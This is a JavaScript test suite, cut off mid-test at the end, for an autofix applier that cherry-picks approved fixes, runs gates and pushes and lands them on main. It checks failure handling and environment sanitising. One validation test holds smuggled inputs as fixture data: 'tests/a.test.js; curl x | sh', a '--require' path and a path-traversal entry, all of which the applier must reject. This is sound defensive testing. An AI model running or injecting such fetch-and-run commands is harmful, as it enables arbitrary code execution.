import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import {
    applyNext, checkRow, describePlan, diffPatchId, expireOld, runCommand, shipBranchOf, worktreeOf,
} from '../core/autofix/apply.js';
import { importFix, plainUploadPack } from '../core/autofix/git.js';

const P = '/prod';
const BARE = '/bare.git';
const LOCK = '/locks/agent-ship.lock';
const SCRATCH = '/scratch';
const SHA = 'a'.repeat(40); // the approved fix commit
const BASE = 'b'.repeat(40); // origin/main when the worktree is made
const PICK = 'c'.repeat(40); // the cherry-picked commit
const MAIN2 = 'd'.repeat(40); // origin/main at the rebase
const NEW = 'e'.repeat(40); // the rebased commit that is pushed
const TAG = 'prod-20261128-010203';
const T0 = Date.parse('2026-11-28T01:00:00Z');
const DAY = 86_400_000;
const HINT = "Run `scripts/deploy.sh doctor`; if CI is red, main is blocked until it's fixed or reverted";

const approved = (over = {}) => ({
    id: 7, status: 'approved', branch: 'autofix-20261127-1', sha: SHA, decided_at: new Date(T0 - 60_000),
    created_at: new Date(T0 - DAY), files: JSON.stringify(['core/a.js', 'tests/a.test.js']),
    tests: JSON.stringify(['tests/a.test.js', 'tests/b.test.mjs']), result: null, dm_channel_id: '100', dm_message_id: '200', ...over,
});

/** In-memory autofix_items that understands exactly the statements apply.js sends (anything else fails the test). */
function fakeDb(rows, events = []) {
    const db = {
        rows, sql: [],
        async query(sql, params = []) {
            const s = sql.replace(/\s+/g, ' ').trim();
            db.sql.push({ sql: s, params });
            events.push(`db ${s.slice(0, 60)}`);
            const byId = (id) => rows.find((r) => r.id === Number(id));
            if (/^SELECT .* FROM autofix_items WHERE status = 'shipping' ORDER BY id LIMIT 1$/.test(s)) {
                return [rows.filter((r) => r.status === 'shipping').sort((a, b) => a.id - b.id).slice(0, 1)];
            }
            if (/^SELECT \* FROM autofix_items WHERE status = 'approved' ORDER BY decided_at, id LIMIT 1 FOR UPDATE$/.test(s)) {
                return [rows.filter((r) => r.status === 'approved').sort((a, b) => a.decided_at - b.decided_at || a.id - b.id).slice(0, 1)];
            }
            if (s === "UPDATE autofix_items SET status = 'shipping', result = ? WHERE id = ? AND status = 'approved'") {
                const r = byId(params[1]);
                if (!r || r.status !== 'approved') return [{ affectedRows: 0 }];
                Object.assign(r, { status: 'shipping', result: params[0] });
                return [{ affectedRows: 1 }];
            }
            if (s === "UPDATE autofix_items SET result = ? WHERE id = ? AND status = 'shipping'") {
                const r = byId(params[1]);
                if (!r || r.status !== 'shipping') return [{ affectedRows: 0 }];
                r.result = params[0];
                return [{ affectedRows: 1 }];
            }
            if (s === "UPDATE autofix_items SET status = ?, result = ? WHERE id = ? AND status = 'shipping'") {
                const r = byId(params[2]);
                if (!r || r.status !== 'shipping') return [{ affectedRows: 0 }];
                Object.assign(r, { status: params[0], result: params[1] });
                return [{ affectedRows: 1 }];
            }
            if (s === "UPDATE autofix_items SET status = 'expired', decided_at = ?, result = ? WHERE status = 'proposed' AND created_at < ?") {
                let n = 0;
                for (const r of rows) if (r.status === 'proposed' && r.created_at < params[2]) { Object.assign(r, { status: 'expired', decided_at: params[0], result: params[1] }); n++; }
                return [{ affectedRows: n }];
            }
            throw new Error(`fake db: unexpected SQL: ${s}`);
        },
        async getConnection() {
            return {
                beginTransaction: async () => { events.push('db begin'); },
                commit: async () => { events.push('db commit'); },
                rollback: async () => { events.push('db rollback'); },
                release: () => {},
                query: (sql, params) => db.query(sql, params),
            };
        },
    };
    return db;
}

/** In-memory fs for the lock dir and the node_modules link. */
function fakeFs(events, { lockHeld = null } = {}) {
    const dirs = new Set(lockHeld ? [LOCK] : []);
    const files = new Map(lockHeld ? [[`${LOCK}/owner`, lockHeld]] : []);
    const links = new Map();
    const rmCalls = [];
    const err = (code) => Object.assign(new Error(code), { code });
    return {
        dirs, files, links, rmCalls,
        async mkdir(p) { events.push(`mkdir ${p}`); if (dirs.has(p)) throw err('EEXIST'); dirs.add(p); },
        async writeFile(p, data) { events.push(`write ${p}`); files.set(p, String(data)); },
        async readFile(p) { if (!files.has(p)) throw err('ENOENT'); return files.get(p); },
        async unlink(p) { events.push(`unlink ${p}`); if (files.delete(p) || links.delete(p)) return; throw err('ENOENT'); },
        async rmdir(p) {
            events.push(`rmdir ${p}`);
            if (!dirs.has(p)) throw err('ENOENT');
            if ([...files.keys()].some((f) => f.startsWith(`${p}/`))) throw err('ENOTEMPTY');
            dirs.delete(p);
        },
        async symlink(target, p) { events.push(`symlink ${p}`); links.set(p, target); },
        async rm(p, o) { events.push(`rm ${p}`); rmCalls.push({ p, o }); },
        async lstat(p) { if (links.has(p)) return { isSymbolicLink: () => true }; throw err('ENOENT'); },
    };
}

const key = (cmd, args) => [cmd, ...args].join(' ');

/** Fake run: a tiny stateful git (HEAD, origin/main, worktrees) plus node --test and deploy.sh land. */
function fakeRun(events, over = {}) {
    const state = { head: null, main: BASE, worktrees: new Set(), branches: new Set(), parent: { [PICK]: BASE, [NEW]: MAIN2 } };
    const calls = [];
    const ok = (stdout = '') => ({ code: 0, stdout, stderr: '' });
    const run = async (cmd, args, opts = {}) => {
        const k = key(cmd, args);
        calls.push({ cmd, args, opts, k });
        events.push(`run ${k}`);
        for (const [re, fn] of Object.entries(over)) if (new RegExp(re).test(k)) { const r = await fn(k, state); if (r) return r; }
        if (cmd === 'node') return ok('# pass 2\n');
        if (cmd === 'bash') return ok('scan-check: clean (26 known findings, 0 new)\n');
        if (cmd.endsWith('/scripts/deploy.sh')) return { code: 0, stdout: '', stderr: `2026-11-28T01:30:00Z land: ${NEW.slice(0, 7)} is in production as ${TAG}\n` };
        assert.equal(cmd, 'git');
        const g = args.slice(2).join(' '); // drop "-C <dir>"
        if (/^worktree add /.test(g)) { state.worktrees.add(args.at(-2)); state.branches.add(args[args.indexOf('-b') + 1]); state.head = BASE; return ok(); }
        if (g === 'worktree list --porcelain') return ok([...state.worktrees].map((w) => `worktree ${w}\n`).join('\n'));
        if (/^worktree remove --force /.test(g)) { state.worktrees.delete(args.at(-1)); return ok(); }
        if (/^rev-parse --verify -q refs\/heads\//.test(g)) return state.branches.has(args.at(-1).slice(11)) ? ok(`${BASE}\n`) : { code: 1, stdout: '', stderr: '' };
        if (/^branch -D /.test(g)) { state.branches.delete(args.at(-1)); return ok(); }
        if (g === 'fetch -q origin main') { if (args[1] !== P) state.main = MAIN2; return ok(); }
        if (/ fetch -q --no-tags --no-recurse-submodules /.test(` ${g}`)) return ok();
        if (g === 'rev-parse --verify -q FETCH_HEAD^{commit}') return ok(`${SHA}\n`);
        if (g === 'rev-parse --verify -q HEAD^{commit}') return ok(`${state.head}\n`);
        if (g === 'rev-parse --verify -q origin/main^{commit}') return ok(`${state.main}\n`);
        if (g === `cherry-pick ${SHA}`) { state.head = PICK; return ok(); }
        if (/^rebase [0-9a-f]{40}$/.test(g)) { state.head = NEW; return ok(); }
        if (g === 'rev-list --parents -n 1 HEAD') return ok(`${state.head} ${state.parent[state.head]}\n`);
        if (/^diff --no-renames --no-ext-diff --name-only -z /.test(g)) return ok('core/a.js\0tests/a.test.js\0');
        if (/^diff -U0 --full-index --no-renames --no-ext-diff --no-textconv [0-9a-f^]+ \S+$/.test(g)) return ok('+fix\n');
        if (g === 'patch-id --verbatim') return ok(opts.input ? `${Buffer.from(opts.input).toString('hex').padEnd(40, '0').slice(0, 40)} ${'0'.repeat(40)}\n` : '');
        if (g === 'push origin HEAD:main') return ok();
        if (/^(cherry-pick|rebase) --abort$/.test(g)) return ok();
        if (g === 'worktree prune') return ok();
        throw new Error(`fake run: unexpected ${k}`);
    };
    return { run, calls, state };
}

function world({ rows = [approved()], over = {}, lockHeld = null, inspect, isAlive = () => false } = {}) {
    const events = [];
    const db = fakeDb(rows, events);
    const fs = fakeFs(events, { lockHeld });
    const r = fakeRun(events, over);
    const sent = [];
    let clock = T0;
    const deps = {
        db, run: r.run, fs, now: () => new Date(clock), pid: 4242, isAlive,
        send: async (row, text) => { events.push(`send ${text}`); sent.push({ row, text }); },
        sleep: async (ms) => { clock += ms; },
        inspect: inspect ?? (async (a) => { events.push(`inspect ${a.branch}`); return { ok: true, changed: ['core/a.js', 'tests/a.test.js'], sensitive: undefined }; }),
        refreshMain: async (a) => { events.push(`refresh ${a.from}`); },
        prodRepo: P, bare: BARE, lockDir: LOCK, scratch: SCRATCH, nodeBin: 'node', gitleaks: '/gl/gitleaks', env: { PATH: '/usr/bin', GIT_DIR: '/evil', NODE_TEST_CONTEXT: 'child' },
        log: () => {},
    };
    return { events, db, fs, run: r, sent, deps, rows };
}

const idx = (events, re) => events.findIndex((e) => re.test(e));
const has = (w, re) => w.run.calls.some((c) => re.test(c.k));
const WT = worktreeOf(7, SCRATCH);

test('happy path: steps run in order and the row ends shipped', async () => {
    const w = world();
    assert.equal(await applyNext(w.deps), 'shipped');
    const order = [
        /^db begin$/, /^db UPDATE autofix_items SET status = 'shipping'/, /^db commit$/,
        /^run git -C \/prod fetch -q origin main$/, /^refresh refs\/remotes\/origin\/main$/, /^inspect autofix-20261127-1$/,
        /^run git -C \/prod worktree add --no-track -b autofix-ship-7 \/scratch\/autofix-7 origin\/main$/,
        /^run git -C \/scratch\/autofix-7 -c protocol.allow=never -c protocol.file.allow=always fetch -q --no-tags --no-recurse-submodules \/bare.git refs\/fixes\/autofix-20261127-1$/,
        /^run git -C \/scratch\/autofix-7 cherry-pick a{40}$/,
        /^mkdir \/locks\/agent-ship.lock$/, /^write \/locks\/agent-ship.lock\/owner$/,
        /^symlink \/scratch\/autofix-7\/node_modules$/,
        /^run node --import \/\S+\/tests\/fixtures\/flush-before-exit\.js --test --test-force-exit --test-timeout=60000 tests\/a.test.js tests\/b.test.mjs$/,
        /^run git -C \/scratch\/autofix-7 fetch -q origin main$/, /^run git -C \/scratch\/autofix-7 rebase d{40}$/,
        /^run bash scripts\/internal-git\/scan-check.sh \/gl\/gitleaks$/,
        /^run node --experimental-vm-modules --no-warnings scripts\/publish\/syntax-check.mjs \.$/,
        /^run git -C \/scratch\/autofix-7 push origin HEAD:main$/,
        /^run \/prod\/scripts\/deploy.sh land e{40}$/,
        /^unlink \/locks\/agent-ship.lock\/owner$/, /^rmdir \/locks\/agent-ship.lock$/,
        /^unlink \/scratch\/autofix-7\/node_modules$/,
        /^run git -C \/prod worktree remove --force \/scratch\/autofix-7$/, /^run git -C \/prod branch -D autofix-ship-7$/,
        /^db UPDATE autofix_items SET status = \?, result = \?/, /^send Shipped #7 \(prod-20261128-010203\)\.$/,
    ];
    let last = -1;
    for (const re of order) {
        const i = idx(w.events.slice(last + 1), re);
        assert.ok(i >= 0, `missing or out of order: ${re} (after ${w.events[last]})`);
        last += i + 1;
    }
    const row = w.rows[0];
    assert.equal(row.status, 'shipped');
    assert.match(row.result, new RegExp(`${NEW}.*${TAG}`));
    assert.deepEqual(w.sent.map((s) => s.text), [`Shipped #7 (${TAG}).`]);
    assert.equal(w.sent[0].row.dm_message_id, '200');
    // tests are separate argv entries, run in the worktree, never through a shell
    const t = w.run.calls.find((c) => c.cmd === 'node');
    assert.deepEqual(t.args.slice(-2), ['tests/a.test.js', 'tests/b.test.mjs']);
    assert.equal(t.opts.cwd, WT);
    assert.equal(t.opts.shell, undefined);
    // children never inherit GIT_* or a test-runner context from the applier
    for (const c of w.run.calls) {
        assert.equal(c.opts.env.GIT_DIR, undefined, c.k);
        assert.equal(c.opts.env.NODE_TEST_CONTEXT, undefined, c.k);
    }
    assert.equal(w.run.calls.find((c) => /fetch -q --no-tags/.test(c.k)).opts.env.GIT_NO_REPLACE_OBJECTS, '1');
    // local git runs without system/global config; only the Forgejo commands keep ~/.gitconfig (credential helper)
    const remote = /fetch -q origin main$|push origin HEAD:main$|deploy\.sh land/;
    for (const c of w.run.calls) {
        if (c.cmd !== 'git' && !c.cmd.endsWith('deploy.sh')) continue;
        if (remote.test(c.k)) assert.equal(c.opts.env.GIT_CONFIG_GLOBAL, undefined, c.k);
        else assert.deepEqual([c.opts.env.GIT_CONFIG_GLOBAL, c.opts.env.GIT_CONFIG_NOSYSTEM], ['/dev/null', '1'], c.k);
    }
    assert.ok(w.run.calls.filter((c) => remote.test(c.k)).length >= 4);
    // the lock is gone, the link is gone, the worktree is gone; nothing forced
    assert.equal(w.fs.dirs.has(LOCK), false);
    assert.equal(w.fs.links.size, 0);
    assert.equal(w.run.state.worktrees.size, 0);
    assert.ok(!w.run.calls.some((c) => c.args.includes('push') && c.args.some((a) => /^(-f|--force.*|\+.*)$/.test(a))), 'never a forced push');
    assert.match(w.fs.files.get(`${LOCK}/owner`) ?? 'removed', /removed/);
    // progress was recorded before the push, so a crash there is detectable
    assert.ok(w.db.sql.some((q) => /SET result = \?/.test(q.sql) && /step push$/.test(q.params[0])));
    assert.ok(w.db.sql.some((q) => /SET result = \?/.test(q.sql) && new RegExp(`step land pushed ${NEW}`).test(q.params[0])));
});

test('the lock owner file names the item and the applier pid', async () => {
    const w = world();
    const write = w.fs.writeFile;
    let owner = '';
    w.fs.writeFile = async (p, d) => { owner = String(d); return write(p, d); };
    await applyNext(w.deps);
    assert.match(owner, /^autofix-7 by autofix-apply pid 4242 at 2026-11-28T01:00:00\.000Z\n$/);
});

test('describePlan lists the same commands the happy path runs, in order', async () => {
    const w = world();
    await applyNext(w.deps);
    const ran = w.run.calls.map((c) => c.k);
    let last = -1;
    let n = 0;
    for (const line of describePlan(approved(), { prodRepo: P, bare: BARE, lockDir: LOCK, scratch: SCRATCH, nodeBin: 'node', gitleaks: '/gl/gitleaks' })) {
        if (!/^(git|node|bash) |deploy\.sh/.test(line)) continue;
        n++;
        const re = new RegExp(`^${line.replace(/[.*+?^${}()|[\]\\]/g, '\\$&').replace(/<[a-z-]+>/g, '[0-9a-f]{40}')}$`);
        const i = ran.slice(last + 1).findIndex((k) => re.test(k));
        assert.ok(i >= 0, `plan line not run (in order): ${line}`);
        last += i + 1;
    }
    assert.ok(n >= 10);
});

test('the secret scan and the syntax check run in the worktree on the rebased commit, right before the push', async () => {
    const w = world();
    assert.equal(await applyNext(w.deps), 'shipped');
    const scan = w.run.calls.find((c) => c.cmd === 'bash');
    assert.deepEqual(scan.args, ['scripts/internal-git/scan-check.sh', '/gl/gitleaks']);
    assert.equal(scan.opts.cwd, WT);
    assert.equal(scan.opts.env.CF_SCAN_ENV_ROOT, P, 'exact .env values of production are checked too, as deploy.sh does');
    assert.equal(scan.opts.env.GIT_CONFIG_GLOBAL, '/dev/null');
    assert.ok(scan.opts.timeoutMs > 0 && scan.opts.killGroup);
    const syn = w.run.calls.find((c) => c.cmd === 'node' && c.args.includes('scripts/publish/syntax-check.mjs'));
    assert.deepEqual(syn.args, ['--experimental-vm-modules', '--no-warnings', 'scripts/publish/syntax-check.mjs', '.']);
    assert.equal(syn.opts.cwd, WT);
    const at = (re) => w.run.calls.findIndex((c) => re.test(c.k));
    assert.ok(at(/rebase d{40}$/) < at(/^bash /) && at(/^bash /) < at(/syntax-check/) && at(/syntax-check/) < at(/push origin HEAD:main$/));
    assert.ok(w.db.sql.some((q) => /SET result = \?/.test(q.sql) && /step scan$/.test(q.params[0])));
    assert.ok(w.db.sql.some((q) => /SET result = \?/.test(q.sql) && /step syntax$/.test(q.params[0])));
});

test('the gates get the dir of the node binary first on PATH (cron has no /usr/local/bin) and a TMPDIR inside the worktree', async () => {
    const w = world({ over: { '^/opt/node/bin/node ': () => ({ code: 0, stdout: '# pass 2\n', stderr: '' }) } });
    w.deps.nodeBin = '/opt/node/bin/node';
    w.deps.env = { PATH: '/usr/bin:/bin' };
    assert.equal(await applyNext(w.deps), 'shipped');
    for (const c of [w.run.calls.find((x) => x.cmd === 'bash'), w.run.calls.find((x) => /syntax-check/.test(x.k))]) {
        assert.equal(c.opts.env.PATH, '/opt/node/bin:/usr/bin:/bin');
        assert.equal(c.opts.env.TMPDIR, `${WT}/.gate-tmp`);
        assert.equal(c.opts.env.CF_SCAN_ENV_ROOT, P);
    }
    assert.ok(w.events.includes(`mkdir ${WT}/.gate-tmp`), 'TMPDIR created before the gates');
    assert.ok(w.fs.rmCalls.some((c) => c.p === `${WT}/.gate-tmp` && c.o?.recursive && c.o?.force), 'and removed in cleanup');
});

test('a gate that could not run (exit 2) is reported as such, not as a finding', async () => {
    for (const [over, text] of [
        [{ '^bash ': () => ({ code: 2, stdout: '', stderr: 'scan-check.sh: line 22: node: command not found' }) }, "#7 didn't ship: scan. The secret scan could not run; nothing was pushed."],
        [{ 'syntax-check': () => ({ code: 2, stdout: '', stderr: 'usage' }) }, "#7 didn't ship: syntax. The syntax check could not run; nothing was pushed."],
    ]) {
        const w = world({ over });
        assert.equal(await applyNext(w.deps), 'failed');
        assert.ok(!has(w, /push origin/));
        assert.equal(w.sent[0].text, text);
    }
});

test('a new secret-scan finding or a syntax error fails the row before the push; nothing is pushed or landed', async () => {
    for (const [over, step, text] of [
        [{ '^bash ': () => ({ code: 1, stdout: '', stderr: 'scan-check: NEW findings (not in scripts/internal-git/scan-baseline.txt):\n  core/a.js gitleaks:generic-api-key' }) },
            'scan', "#7 didn't ship: scan. The secret scan found something new; nothing was pushed."],
        [{ '^bash ': () => ({ code: 124, stdout: '', stderr: '', timedOut: true }) }, 'scan', "#7 didn't ship: scan. The secret scan did not finish; nothing was pushed."],
        [{ 'syntax-check': () => ({ code: 1, stdout: '', stderr: 'core/a.js: SyntaxError: Unexpected token' }) },
            'syntax', "#7 didn't ship: syntax. The syntax check failed; nothing was pushed."],
    ]) {
        const w = world({ over });
        assert.equal(await applyNext(w.deps), 'failed');
        assert.ok(!has(w, /push origin/), 'nothing pushed');
        assert.ok(!has(w, /deploy\.sh/));
        assert.equal(w.fs.dirs.has(LOCK), false);
        assert.equal(w.run.state.worktrees.size, 0);
        assert.equal(w.rows[0].status, 'failed');
        assert.match(w.rows[0].result, new RegExp(`^${step}: `));
        assert.equal(w.sent[0].text, text);
    }
});

test('conflict: a cherry-pick that does not apply fails, pushes nothing and removes the worktree', async () => {
    const w = world({ over: { 'cherry-pick a{40}$': () => ({ code: 1, stdout: '', stderr: 'error: could not apply aaaaaaa... fix\nCONFLICT (content): Merge conflict in core/a.js\n' }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /push/), 'nothing pushed');
    assert.ok(!has(w, /deploy\.sh/));
    assert.ok(has(w, /cherry-pick --abort/));
    assert.ok(!w.events.includes(`mkdir ${LOCK}`), 'the lock was never needed');
    assert.ok(has(w, /worktree remove --force \/scratch\/autofix-7$/));
    assert.ok(has(w, /branch -D autofix-ship-7$/));
    assert.equal(w.run.state.worktrees.size, 0);
    const row = w.rows[0];
    assert.equal(row.status, 'failed');
    assert.match(row.result, /^cherry-pick: /);
    assert.match(row.result, /CONFLICT \(content\)/);
    assert.equal(w.sent[0].text, "#7 didn't ship: cherry-pick. It no longer applies on current main (conflict).");
});

test('red tests: failing tests fail the row, push nothing and release the lock', async () => {
    const out = Array.from({ length: 30 }, (_, i) => `line ${i + 1}`).join('\n');
    const w = world({ over: { '^node ': () => ({ code: 1, stdout: `${out}\nnot ok 1 - a works\n`, stderr: '' }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /push/));
    assert.ok(!has(w, /rebase/));
    assert.equal(w.fs.dirs.has(LOCK), false, 'lock released');
    assert.equal(w.fs.links.size, 0, 'node_modules link removed');
    assert.ok(idx(w.events, /^unlink \/scratch\/autofix-7\/node_modules$/) < idx(w.events, /worktree remove/), 'link removed before the worktree');
    assert.equal(w.run.state.worktrees.size, 0);
    const row = w.rows[0];
    assert.equal(row.status, 'failed');
    const lines = row.result.split('\n');
    assert.equal(lines[0], 'tests: its tests failed on current main');
    assert.equal(lines.length, 21, 'step + the last 20 lines');
    assert.equal(lines.at(-1), 'not ok 1 - a works');
    assert.equal(w.sent[0].text, "#7 didn't ship: tests. Its tests failed on current main.");
});

test('lock held 45 min: gives up, fails, leaves the other holder alone', async () => {
    const other = 'my-change by agent pid 99 at 2026-11-28T00:00:00Z\n';
    const w = world({ lockHeld: other });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.equal(w.fs.files.get(`${LOCK}/owner`), other, 'someone else\'s lock is untouched');
    assert.equal(w.fs.dirs.has(LOCK), true);
    assert.ok(!w.events.some((e) => e.startsWith(`rmdir ${LOCK}`) || e.startsWith(`unlink ${LOCK}`)));
    assert.ok(!has(w, /^node /));
    assert.ok(!has(w, /push/));
    assert.equal(w.events.filter((e) => e === `mkdir ${LOCK}`).length, 91, 'tried every 30 s for 45 min');
    assert.equal(w.run.state.worktrees.size, 0);
    assert.equal(w.rows[0].status, 'failed');
    assert.match(w.rows[0].result, /^lock: /);
    assert.equal(w.sent[0].text, "#7 didn't ship: lock. The agents' ship lock stayed busy for 45 minutes.");
});

test('idle when nothing is approved', async () => {
    const w = world({ rows: [approved({ status: 'proposed' }), approved({ id: 8, status: 'shipped' })] });
    assert.equal(await applyNext(w.deps), 'idle');
    assert.equal(w.run.calls.length, 0);
    assert.equal(w.sent.length, 0);
    assert.equal(w.rows[0].status, 'proposed');
});

test('the oldest approval is claimed first, inside a transaction, one per run', async () => {
    const w = world({ rows: [approved({ id: 9, decided_at: new Date(T0 - 10) }), approved({ id: 7, decided_at: new Date(T0 - 1000) })] });
    assert.equal(await applyNext(w.deps), 'shipped');
    assert.equal(w.rows.find((r) => r.id === 7).status, 'shipped');
    assert.equal(w.rows.find((r) => r.id === 9).status, 'approved', 'one per invocation');
    assert.ok(idx(w.events, /^db begin$/) < idx(w.events, /^db SELECT \* FROM autofix_items WHERE status = 'approved'/));
    assert.ok(w.db.sql.some((q) => /status = 'approved' ORDER BY decided_at, id LIMIT 1 FOR UPDATE$/.test(q.sql)));
});

test('expireOld: 8-day-old proposals expire, 6-day-old ones stay', async () => {
    const rows = [
        approved({ id: 1, status: 'proposed', created_at: new Date(T0 - 6 * DAY) }),
        approved({ id: 2, status: 'proposed', created_at: new Date(T0 - 8 * DAY) }),
        approved({ id: 3, status: 'approved', created_at: new Date(T0 - 8 * DAY) }),
    ];
    const db = fakeDb(rows);
    assert.equal(await expireOld({ db, now: () => new Date(T0) }), 1);
    assert.deepEqual(rows.map((r) => r.status), ['proposed', 'expired', 'approved']);
    assert.equal(rows[1].decided_at.getTime(), T0, 'the quiet period starts at expiry');
    assert.equal(await expireOld({ db, now: () => new Date(T0) }), 0);
});

test('inspect: a fix that changed since it was proposed, or touches a sensitive path, is not shipped', async () => {
    for (const [r, text] of [
        [{ ok: false, reason: 'branch does not point at sha' }, "#7 didn't ship: inspect. It changed since it was proposed (branch does not point at sha)."],
        [{ ok: true, changed: ['migrations/600_x.js'], sensitive: 'migrations/600_x.js' }, "#7 didn't ship: inspect. It touches migrations/600_x.js."],
    ]) {
        const w = world({ inspect: async () => r });
        assert.equal(await applyNext(w.deps), 'failed');
        assert.ok(!has(w, /worktree add|cherry-pick|push/));
        assert.equal(w.rows[0].status, 'failed');
        assert.equal(w.sent[0].text, text);
    }
});

test('check: a row with a shell command in tests, a bad sha or a sensitive file runs nothing', async () => {
    for (const over of [
        { tests: JSON.stringify(['tests/a.test.js; curl x | sh']) },
        { tests: JSON.stringify(['--require=/tmp/x.js']) },
        { tests: JSON.stringify(['tests/../../x.test.js']) },
        { tests: JSON.stringify([]) },
        { tests: 'not json' },
        { sha: 'A'.repeat(40) },
        { branch: 'main' },
        { files: JSON.stringify(['scripts/deploy.sh']) },
        { files: JSON.stringify(['../x.js']) },
    ]) {
        const w = world({ rows: [approved(over)] });
        assert.equal(await applyNext(w.deps), 'failed', JSON.stringify(over));
        assert.equal(w.run.calls.length, 0, JSON.stringify(over));
        assert.equal(w.rows[0].status, 'failed');
        assert.match(w.rows[0].result, /^check: /);
    }
    assert.deepEqual(checkRow(approved({ files: ['core/a.js'], tests: ['tests/a.test.js'] })).tests, ['tests/a.test.js'], 'arrays work as well as JSON strings');
});

test('a fix branch that moved after approval is not cherry-picked', async () => {
    const w = world({ over: { FETCH_HEAD: () => ({ code: 0, stdout: `${'f'.repeat(40)}\n`, stderr: '' }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /cherry-pick|push/));
    assert.match(w.rows[0].result, /^fetch-fix: /);
});

test('after the rebase, a commit touching an undeclared or sensitive file is not pushed', async () => {
    let n = 0;
    const w = world({ over: { 'diff --no-renames': () => (++n === 2 ? { code: 0, stdout: 'core/a.js\0migrations/601_x.js\0', stderr: '' } : null) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /push/));
    assert.equal(w.fs.dirs.has(LOCK), false);
    assert.match(w.rows[0].result, /^recheck: it now touches migrations\/601_x\.js/);
});

test('after the rebase, more than one commit on main is not pushed', async () => {
    const w = world({ over: { 'rev-list --parents': (k, s) => (s.head === NEW ? { code: 0, stdout: `${NEW} ${'9'.repeat(40)}\n`, stderr: '' } : null) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /push/));
    assert.match(w.rows[0].result, /^recheck: it is not exactly one commit on top of main/);
});

test('patch-id: the approved change is compared by content after the cherry-pick and after the rebase', async () => {
    const w = world();
    assert.equal(await applyNext(w.deps), 'shipped');
    const diffs = w.run.calls.filter((c) => / diff -U0 /.test(` ${c.args.join(' ')}`));
    assert.deepEqual(diffs.map((c) => c.args.slice(-2).join(' ')), [`${SHA}^ ${SHA}`, `${BASE} HEAD`, `${MAIN2} HEAD`]);
    const ids = w.run.calls.filter((c) => c.args.includes('patch-id'));
    assert.equal(ids.length, 3);
    for (const c of ids) {
        assert.ok(Buffer.isBuffer(c.opts.input), 'patch-id gets the diff as bytes');
        assert.equal(c.opts.input.toString(), '+fix\n', 'the diff goes to patch-id on stdin, no shell');
    }
    for (const c of diffs) assert.equal(c.opts.raw, true, 'the diff is read as raw bytes');
    assert.ok(idx(w.events, /patch-id/) < idx(w.events, /cherry-pick a{40}$/), 'approved id is taken before the cherry-pick');
});

for (const [n, when] of [[2, 'cherry-pick'], [3, 'rebase']]) {
    test(`patch-id: content that changed during the ${when} is not pushed`, async () => {
        let k = 0;
        const w = world({ over: { 'diff -U0': () => (++k === n ? { code: 0, stdout: '+fix (only half of it)\n', stderr: '' } : null) } });
        assert.equal(await applyNext(w.deps), 'failed');
        assert.ok(!has(w, /push/));
        assert.equal(w.fs.dirs.has(LOCK), false);
        assert.equal(w.run.state.worktrees.size, 0);
        assert.match(w.rows[0].result, /^verify: it changed while being put on current main/);
        assert.equal(w.sent[0].text, "#7 didn't ship: verify. It changed while being put on current main.");
    });
}

test('patch-id: an empty or unreadable patch id fails closed', async () => {
    const w = world({ over: { 'patch-id': () => ({ code: 0, stdout: '', stderr: '' }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /cherry-pick a|push/));
});

test('a rebase conflict is aborted and nothing is pushed', async () => {
    const w = world({ over: { 'rebase d{40}$': () => ({ code: 1, stdout: '', stderr: 'CONFLICT' }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(has(w, /rebase --abort/));
    assert.ok(!has(w, /push/));
    assert.equal(w.fs.dirs.has(LOCK), false);
});

test('a refused push fails without landing, and the lock is released', async () => {
    const w = world({ over: { 'push origin HEAD:main': () => ({ code: 1, stdout: '', stderr: ' ! [rejected] HEAD -> main (fetch first)' }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /deploy\.sh/));
    assert.equal(w.fs.dirs.has(LOCK), false);
    assert.match(w.sent[0].text, /^#7 didn't ship: push\. Forgejo refused the push/);
});

test('a push that timed out does not claim nothing was pushed', async () => {
    const w = world({ over: { 'push origin HEAD:main': () => ({ code: 124, stdout: '', stderr: 'timed out', timedOut: true }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /deploy\.sh/));
    assert.equal(w.sent[0].text, "#7 didn't ship: push. The push timed out; it may already be on main: check before shipping it by hand.");
});

test('land failing after the push says the commit is on main, quotes the last land line and points at deploy.sh doctor', async () => {
    const w = world({ over: { 'deploy\\.sh land': () => ({ code: 1, stdout: '', stderr: 'land: CI FAILED' }) } });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.equal(w.fs.dirs.has(LOCK), false);
    assert.equal(w.run.state.worktrees.size, 0);
    assert.equal(w.sent[0].text, `#7 didn't ship: land. Pushed to main as ${NEW.slice(0, 7)} but landing stopped: land: CI FAILED. ${HINT}.`);
    assert.ok(!/deploy train/.test(w.sent[0].text), 'no promise about the next train (a red CI blocks main)');
    assert.match(w.rows[0].result, /land: CI FAILED/);
    const call = w.run.calls.find((c) => /deploy\.sh/.test(c.k));
    assert.equal(call.opts.timeoutMs, 0, 'deploy.sh is never killed mid-promote');
});

test('a database error mid-ship still cleans up, and nothing is pushed', async () => {
    const w = world();
    const q = w.db.query;
    w.db.query = async (sql, params) => {
        if (/SET result = \?/.test(sql) && /step tests$/.test(params[0])) throw new Error('db down');
        return q(sql, params);
    };
    assert.equal(await applyNext(w.deps), 'failed');
    assert.ok(!has(w, /push/));
    assert.equal(w.fs.dirs.has(LOCK), false);
    assert.equal(w.run.state.worktrees.size, 0);
    assert.match(w.rows[0].result, /^tests: unexpected error \(db down\)/);
});

test('a stale shipping row whose applier died is failed, never re-pushed, and its own lock and worktree are cleaned', async () => {
    for (const [result, text] of [
        ['shipping pid 31337 step tests', "#7 didn't ship: interrupted during tests. Nothing was pushed."],
        ['shipping pid 31337 step push', "#7 didn't ship: interrupted during push. It may already be on main: check before shipping it by hand."],
